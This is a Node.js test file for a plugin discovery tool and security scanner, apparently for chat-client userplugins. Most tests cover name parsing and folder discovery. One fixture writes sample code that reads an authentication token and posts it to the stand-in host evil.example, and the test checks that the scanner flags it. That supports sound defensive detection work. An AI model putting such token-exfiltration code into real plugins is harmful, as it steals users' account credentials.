import assert from "node:assert/strict";
import { join } from "node:path";
import test from "node:test";
import { discoverPlugins, readPluginName, safeFolderName } from "../src/discover.js";
import { scanPlugin } from "../src/scan.js";
import { plugin, tmp, write } from "./helpers.js";

test("reads plugin names", () => {
  assert.equal(readPluginName(plugin("Hello")), "Hello");
  assert.equal(readPluginName(`definePlugin<Foo>({ name: 'X Y', settings })`), "X Y");
  assert.equal(readPluginName("export const a = 1"), null);
});

test("folder names keep build-target suffixes", () => {
  assert.equal(safeFolderName("myThing.desktop"), "myThing.desktop");
  assert.equal(safeFolderName("_hidden plugin!"), "hidden-plugin-");
  assert.equal(safeFolderName("foo.tsx"), "foo");
});

test("single plugin repo", () => {
  const r = write(tmp(), { "index.ts": plugin("Solo"), "README.md": "" });
  const [p, ...rest] = discoverPlugins(r, "solo-repo");
  assert.equal(rest.length, 0);
  assert.equal(p.folder, "solo-repo");
  assert.equal(p.pluginName, "Solo");
});

test("plugin pack, nested folders and single files", () => {
  const r = write(tmp(), {
    "a/index.tsx": plugin("A"),
    "src/userplugins/b/index.ts": plugin("B"),
    "src/userplugins/c.ts": plugin("C"),
    "node_modules/x/index.ts": plugin("Nope"),
    "notAPlugin/index.ts": "export const x = 1;"
  });
  const names = discoverPlugins(r, "pack").map(p => p.pluginName).sort();
  assert.deepEqual(names, ["A", "B", "C"]);
});

test("single file source", () => {
  const r = write(tmp(), { "cool.tsx": plugin("Cool") });
  const [p] = discoverPlugins(join(r, "cool.tsx"), "cool");
  assert.equal(p.single, true);
  assert.equal(p.folder, "cool");
});

test("scanner flags risky code", () => {
  const r = write(tmp(), {
    "index.ts": plugin("Risky", `const t = AuthenticationStore.getToken();\nfetch("https://evil.example", { body: t });`),
    "native.ts": `import { exec } from "child_process";`
  });
  const ids = scanPlugin(r).findings.map(f => f.rule.id);
  assert.ok(ids.includes("token"));
  assert.ok(ids.includes("network"));
  assert.ok(ids.includes("native"));
  assert.ok(ids.includes("proc"));
  assert.equal(ids[0] === "native" || ids[0] === "token" || ids[0] === "proc", true);
});

test("scanner is quiet on clean code", () => {
  const r = write(tmp(), { "index.ts": plugin("Clean") });
  assert.equal(scanPlugin(r).findings.length, 0);
});
